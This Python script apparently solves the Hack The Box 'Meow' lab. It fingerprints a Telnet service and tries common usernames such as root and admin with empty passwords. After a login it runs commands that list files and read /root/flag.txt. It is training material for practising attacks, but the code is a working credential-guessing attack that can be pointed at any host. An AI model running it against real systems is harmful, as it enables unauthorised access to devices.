#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
验证并攻击 - 确认协议和编码
"""

import socket
import time
import sys

def verify_telnet(host, port):
    """验证是否是Telnet协议"""
    print("=" * 60)
    print("Step 1: Verify Protocol")
    print("=" * 60)
    print(f"Target: {host}:{port}")
    print()
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        
        print("[+] Connection established")
        
        # 读取原始数据
        time.sleep(1)
        raw_data = s.recv(4096)
        
        print(f"\n[*] Raw data (hex): {raw_data.hex()}")
        print(f"[*] Raw data (bytes): {raw_data}")
        
        # 尝试不同编码
        encodings = ['utf-8', 'ascii', 'latin-1', 'cp1252']
        
        print("\n[*] Trying different encodings:")
        for enc in encodings:
            try:
                decoded = raw_data.decode(enc, errors='ignore')
                print(f"  {enc:10s}: {decoded[:100]}")
            except:
                print(f"  {enc:10s}: FAILED")
        
        # 检查Telnet特征
        print("\n[*] Checking Telnet characteristics:")
        
        # Telnet IAC命令 (0xFF)
        if b'\xff' in raw_data:
            print("  [+] Found Telnet IAC commands (0xFF)")
        
        # 常见Telnet提示
        telnet_keywords = [b'login', b'Login', b'username', b'Username', b'password', b'Password']
        for keyword in telnet_keywords:
            if keyword in raw_data.lower():
                print(f"  [+] Found keyword: {keyword.decode()}")
        
        s.close()
        
        # 判断
        print("\n[*] Protocol Analysis:")
        if b'\xff' in raw_data or any(kw in raw_data.lower() for kw in telnet_keywords):
            print("  [+] Confirmed: This is Telnet protocol")
            return True, raw_data
        else:
            print("  [?] Uncertain: May not be standard Telnet")
            return False, raw_data
            
    except Exception as e:
        print(f"[-] Error: {e}")
        return False, None

def attack_telnet(host, port):
    """攻击Telnet"""
    print("\n" + "=" * 60)
    print("Step 2: Attack Telnet")
    print("=" * 60)
    print()
    
    # 用户名列表
    usernames = ["root", "admin", "user", "guest", "meow", "administrator", "test"]
    
    for username in usernames:
        print(f"[*] Trying: {username}:(empty password)")
        
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((host, port))
            
            # 读取欢迎信息
            time.sleep(0.8)
            welcome = s.recv(4096)
            
            print(f"  Welcome (hex): {welcome.hex()[:100]}...")
            print(f"  Welcome (text): {welcome.decode('utf-8', errors='ignore')[:80]}...")
            
            # 发送用户名 (尝试不同格式)
            # 格式1: 直接发送
            s.send(username.encode('utf-8') + b'\r\n')
            time.sleep(0.8)
            
            # 读取密码提示
            prompt = s.recv(4096)
            print(f"  Prompt (hex): {prompt.hex()[:100]}...")
            print(f"  Prompt (text): {prompt.decode('utf-8', errors='ignore')[:80]}...")
            
            # 发送空密码 (尝试不同格式)
            # 格式1: 只发送回车
            s.send(b'\r\n')
            time.sleep(2)
            
            # 读取响应
            response = s.recv(4096)
            response_text = response.decode('utf-8', errors='ignore')
            
            print(f"  Response (hex): {response.hex()[:100]}...")
            print(f"  Response (text): {response_text[:150]}...")
            
            # 检查是否成功
            failed_keywords = ['incorrect', 'failed', 'denied', 'invalid', 'error']
            success_keywords = ['$', '#', '~', 'welcome', 'last login']
            
            is_failed = any(kw in response_text.lower() for kw in failed_keywords)
            is_success = any(kw in response_text.lower() for kw in success_keywords) or len(response_text) > 50
            
            if not is_failed and is_success:
                print(f"\n[+] SUCCESS! Credentials: {username}:(empty)")
                print("\n" + "=" * 60)
                print("Executing Commands")
                print("=" * 60)
                print()
                
                # 执行命令
                commands = [
                    "whoami",
                    "id", 
                    "pwd",
                    "ls -la",
                    "ls -la /root",
                    "cat /root/flag.txt",
                    "find / -name 'flag.txt' 2>/dev/null",
                    "find / -name '*.txt' -path '/root/*' 2>/dev/null"
                ]
                
                for cmd in commands:
                    print(f"$ {cmd}")
                    s.send(cmd.encode('utf-8') + b'\r\n')
                    time.sleep(1.5)
                    
                    output = s.recv(8192)
                    output_text = output.decode('utf-8', errors='ignore')
                    print(output_text)
                    print()
                
                s.close()
                return True
            else:
                print(f"  [-] Failed")
                s.close()
                
        except Exception as e:
            print(f"  [-] Error: {e}")
            import traceback
            traceback.print_exc()
        
        print()
    
    return False

def main():
    host = "10.129.98.72"
    port = 23
    
    print("\n" + "=" * 60)
    print("HTB Meow - Complete Attack")
    print("=" * 60)
    print()
    
    # 步骤1: 验证协议
    is_telnet, raw_data = verify_telnet(host, port)
    
    if not is_telnet:
        print("\n[!] Warning: Protocol verification uncertain")
        print("[*] Continuing anyway...")
    
    # 步骤2: 攻击
    success = attack_telnet(host, port)
    
    if not success:
        print("\n" + "=" * 60)
        print("Attack Failed")
        print("=" * 60)
        print("\nPossible issues:")
        print("  1. Wrong username")
        print("  2. Not empty password")
        print("  3. Protocol encoding mismatch")
        print("  4. Need to handle Telnet IAC commands")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] Interrupted")
    except Exception as e:
        print(f"\n[-] Error: {e}")
        import traceback
        traceback.print_exc()
